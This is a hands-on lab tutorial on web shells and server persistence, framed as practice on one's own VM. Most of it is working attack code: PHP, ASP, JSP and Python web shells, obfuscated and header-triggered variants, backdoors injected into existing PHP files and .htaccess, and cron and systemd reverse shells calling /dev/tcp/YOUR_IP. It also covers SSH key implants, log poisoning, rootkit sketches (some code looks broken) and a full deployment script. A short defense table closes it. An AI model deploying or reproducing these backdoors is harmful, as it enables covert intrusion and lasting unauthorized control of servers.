# Web Shell & Backdoor Persistence — Lab

## Overview

After gaining initial access to a web server, you need persistence — a way back in after the admin patches the original hole. This lab covers web shells, hidden backdoors, log poisoning, and rootkit-level persistence. All on your **own VM**.

---

## 1. The Web Shell — Your Beachhead

### Minimal PHP web shell

```php
<?php system($_GET['cmd']); ?>
```

Save as `cmd.php` on the target web server, then:

```bash
curl "http://TARGET_IP/cmd.php?cmd=id"
curl "http://TARGET_IP/cmd.php?cmd=cat%20/etc/passwd"
```

### Stealthier PHP shell (hides in legit files)

```php
<?php
// Hides inside index.php
$c = base64_decode('base64_encoded_command_here');
system($c);
?>
```

Access via a simple request that passes base64-encoded commands in a header:

```php
<?php
// shell.php — passes commands via Cookie header
if(isset($_SERVER['HTTP_COOKIE'])){
    $c = base64_decode(str_replace('auth=','',$_SERVER['HTTP_COOKIE']));
    system($c);
}
?>
```

Usage:

```bash
curl -H "Cookie: auth=aWQ=" http://TARGET_IP/shell.php
# Sends command "id"
```

### One-by-one execution (avoid logging)

```php
<?php
// Execute command letter by letter via query params
$x = $_GET['a'].$_GET['b'].$_GET['c'].$_GET['d'];
system($x);
?>
```

```bash
curl "http://TARGET_IP/shell.php?a=i&b=d&c="
curl "http://TARGET_IP/shell.php?a=c&b=a&c=t&d=%20/etc/passwd"
```

### Image-based shell (hide in a .jpg)

```bash
echo '<?php system($_GET["cmd"]); ?>' >> image.jpg
# The browser still renders the image. URL parameter executes commands.
```

Or use proper polyglot technique:

```bash
# JPEG + PHP polyglot
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg -o shell.jpg
```

---

## 2. Nested & Hidden Backdoors

### Deep directory structure

```bash
# Bury the shell deep in the filesystem
mkdir -p /var/www/html/static/js/vendor/jquery/v3.6/dist/
cp /var/www/html/static/js/vendor/jquery/v3.6/dist/jquery.min.js shell.php
```

### Hidden within legitimate code

Inject into the first available PHP file:

```php
// Inside functions.php or config.php
function _h($s){return base64_decode($s);}
if(isset($_SERVER['HTTP_X_FORWARD'])){
    $c=_h(str_replace('Bearer ','',$_SERVER['HTTP_X_FORWARD']));
    eval($c);
}
```

### Double extension bypass

```bash
# Apache might execute these as PHP
shell.php.gif
shell.php..pdf
shell.php%00.gif  # Null byte (old Apache)
```

### .htaccess backdoor

```bash
# .htaccess that turns any request into a shell
cat > /var/www/html/.htaccess << 'EOF'
RewriteEngine On
RewriteCond %{HTTP_USER_AGENT} ^HackAgent$
RewriteRule .* shell.php [L]
EOF
```

Now any request with User-Agent `HackAgent` runs shell.php.

---

## 3. System-Level Persistence

### Cron-based reverse shell

```bash
# Target: install as www-data (must have crontab access)
(crontab -l 2>/dev/null; echo "*/10 * * * * bash -c 'bash -i >& /dev/tcp/YOUR_IP/4444 0>&1'") | crontab -
```

If crontab isn't accessible, write to system cron dirs:

```bash
echo "*/5 * * * * root /usr/bin/python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"YOUR_IP\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/bash\",\"-i\"])'" > /etc/cron.d/.system-update
```

### SSH authorized keys (if writable)

```bash
# Generate key pair on your machine
ssh-keygen -t ed25519 -f backdoor_key -N "" -q

# Append to target (need write access)
cat backdoor_key.pub >> ~/.ssh/authorized_keys
cat backdoor_key.pub >> /root/.ssh/authorized_keys 2>/dev/null

# Connect anytime
ssh -i backdoor_key root@TARGET_IP
```

### systemd user service

```bash
# Create a user-level systemd service
mkdir -p ~/.config/systemd/user/

cat > ~/.config/systemd/user/.syslog.service << 'EOF'
[Unit]
Description=System Log Sync
[Service]
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/YOUR_IP/4444 0>&1'
Restart=always
RestartSec=60
[Install]
WantedBy=default.target
EOF

systemctl --user enable .syslog.service
systemctl --user start .syslog.service
```

---

## 4. Log Poisoning — Shell from Log Access

If you have read access to logs but not code execution:

### Apache access log poisoning

```bash
# Inject PHP code into Apache access log via User-Agent
curl -A "<?php system(\$_GET['cmd']); ?>" http://TARGET_IP/

# Then include the log file
curl "http://TARGET_IP/shell.php?file=/var/log/apache2/access.log&cmd=id"
```

If there's an LFI (Local File Inclusion):

```bash
curl "http://TARGET_IP/index.php?page=/var/log/apache2/access.log&cmd=id"
```

### SSH log poisoning

```bash
# Attempt SSH login with PHP payload as username
ssh "<?php system(\$_GET['cmd']); ?>@localhost"

# Then include /var/log/auth.log
```

### Mail log poisoning

```bash
# Send an email with PHP code in the subject
swaks --to root@localhost --header "Subject: <?php system(\$_GET['cmd']); ?>"

# Include /var/log/mail.log
```

---

## 5. Rootkit-Level Persistence

### LD_PRELOAD rootkit

```bash
# Shared library that intercepts system() calls
cat > hideme.c << 'EOF'
#include <dlfcn.h>
#include <stdlib.h>

// Hide process from ps
int libiconv_open() {
    return 0;
}

// Hide our files from ls
char *strstr(const char *haystack, const char *needle) {
    static char *(*real_strstr)(const char *, const char *) = NULL;
    if (!real_strstr) real_strstr = dlsym(RTLD_NEXT, "strstr");
    
    if (strstr(needle, "backdoor") || strstr(needle, "shell") || strstr(needle, ".key")) {
        return NULL;
    }
    return real_strstr(haystack, needle);
}
EOF

gcc -shared -fPIC -o hideme.so hideme.c -ldl
export LD_PRELOAD=$PWD/hideme.so
```

### Kernel module rootkit (conceptual)

```c
// Simple LKM that hides files/processes
// Compile: make -C /lib/modules/$(uname -r)/build M=$PWD modules
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/syscalls.h>

void **sys_call_table;

asmlinkage long (*orig_getdents)(unsigned int, struct linux_dirent __user *, unsigned int);

asmlinkage long hooked_getdents(unsigned int fd, struct linux_dirent __user *dirent, unsigned int count) {
    // Check if process is ours, hide if so
    return orig_getdents(fd, dirent, count);
}

static int __init init(void) {
    sys_call_table = (void*)kallsyms_lookup_name("sys_call_table");
    orig_getdents = sys_call_table[__NR_getdents];
    write_cr0(read_cr0() & ~0x10000);  // Disable write protection
    sys_call_table[__NR_getdents] = hooked_getdents;
    write_cr0(read_cr0() | 0x10000);   // Re-enable
    return 0;
}

module_init(init);
module_exit(cleanup);
MODULE_LICENSE("GPL");
```

---

## 6. Full Persistence Pipeline

```bash
#!/bin/bash
# Deploy persistence on a target you already have access to

TARGET=$1
if [ -z "$TARGET" ]; then
    echo "Usage: $0 TARGET_IP"
    exit 1
fi

echo "=== Deploying Persistence ==="

# 1. Deploy web shell to multiple locations
ssh lowpriv@$TARGET "
mkdir -p /var/www/html/.cache/
echo '<?php @eval(\$_GET[chr(99)]);?>' > /var/www/html/.cache/index.php

# 2. Inject into existing PHP file
head -1 /var/www/html/index.php > /tmp/header.php
echo '<?php if(isset(\$_GET[chr(120)])){system(\$_GET[chr(120)]);}?>' >> /tmp/header.php
tail -n +2 /var/www/html/index.php >> /tmp/header.php
cp /tmp/header.php /var/www/html/index.php

# 3. SSH key backdoor
mkdir -p /root/.ssh/ 2>/dev/null
cat /home/lowpriv/.ssh/authorized_keys >> /root/.ssh/authorized_keys 2>/dev/null

# 4. Cron persistence
(crontab -l 2>/dev/null; echo '*/5 * * * * bash -c \"bash -i >& /dev/tcp/YOUR_IP/4444 0>&1\"') | crontab -
"

# 5. Deploy .htaccess backdoor
cat > .htaccess << 'EOF'
RewriteEngine On
RewriteCond %{HTTP_USER_AGENT} ^BackdoorAgent$
RewriteRule .* /var/www/html/.cache/index.php [L]
EOF

scp .htaccess lowpriv@$TARGET:/var/www/html/

echo "[+] Persistence deployed:"
echo "    - Web shell:    http://$TARGET/.cache/index.php?c=id"
echo "    - Injected:     http://$TARGET/index.php?x=id"
echo "    - .htaccess:    curl -A 'BackdoorAgent' http://$TARGET/"
echo "    - SSH:          ssh -i backdoor_key root@$TARGET"
echo "    - Cron:         ncat $TARGET 4444"
```

---

## 7. Detection Evasion

### Obfuscate base64 in PHP shells

```php
<?php
// Obfuscated eval
$z = 's'.'ys'.'tem';
$z(base64_decode(strrev('m'.'dc'.'='.$_GET['x'])));
?>
```

### Time-based activation (only active at specific hours)

```php
<?php
// Only responds between 2-4 AM
if(date('H') >= 2 && date('H') <= 4 && isset($_GET['cmd'])){
    system($_GET['cmd']);
}
?>
```

### IP whitelist

```php
<?php
// Only responds to your IP
$allowed = ['YOUR_IP', 'YOUR_VPS_IP'];
if(in_array($_SERVER['REMOTE_ADDR'], $allowed) && isset($_GET['cmd'])){
    system($_GET['cmd']);
}
?>
```

### Header-based activation

```php
<?php
// Only activates with a specific header combo
if($_SERVER['HTTP_X_AUTH'] === 'Token918273' && $_SERVER['HTTP_X_TS'] > strtotime('-1 hour')){
    eval(base64_decode($_SERVER['HTTP_X_PAYLOAD']));
}
?>
```

Usage:

```bash
# Command: id
PAYLOAD=$(echo -n 'echo 1;' | base64)
curl -H "X-Auth: Token918273" -H "X-TS: $(date +%s)" -H "X-Payload: $PAYLOAD" http://TARGET_IP/shell.php
```

---

## 8. Web Shell Cheat Sheet

### PHP

```php
<?php system($_GET['c']); ?>
<?php passthru($_GET['c']); ?>
<?php eval($_GET['c']); ?>
<?php exec($_GET['c'],$o);print_r($o); ?>
<?php file_put_contents('out.txt',shell_exec($_GET['c'])); ?>
<?php $p=array('c'=>'id');system($p['c']); ?>  # Key array
```

### ASP/ASPX (Windows)

```asp
<% Execute(Request("cmd")) %>
```

```aspx
<%@ Page Language="C#" %>
<% System.Diagnostics.Process.Start("cmd.exe","/c " + Request["cmd"]); %>
```

### JSP (Java)

```jsp
<%= Runtime.getRuntime().exec(request.getParameter("cmd")) %>
```

### Python (WSGI/CGI)

```python
import os; os.system(os.environ.get('QUERY_STRING'))
```

---

## 9. Defense Against Web Shells

| Defense | What it stops |
|---|---|
| File integrity monitoring (AIDE, Tripwire) | Detects new/modified files |
| WAF (ModSecurity) | Blocks eval/system in requests |
| Read-only filesystem | Prevents shell deployment |
| Disable dangerous functions | `disable_functions=exec,system,passthru,shell_exec,eval` in php.ini |
| OWASP shell detection rules | Detects common shell patterns |
| Regular diff against repo | Spot unauthorized changes |
| No writable web directories | Remove 777 permissions |
| SELinux/AppArmor | Confine web server permissions |

---

## Security Notes

- **All labs on your own VM** — deploying backdoors on real systems is a crime
- Web shells are the #1 persistence method in real breaches
- Most web shells are caught by signature-based AV within hours
- Advanced persistence uses **fileless techniques** (registry, memory-only)
- After this lab: audit your own web server with `find /var/www -name "*.php" | xargs grep -l "eval\|system\|exec\|passthru\|shell_exec"`
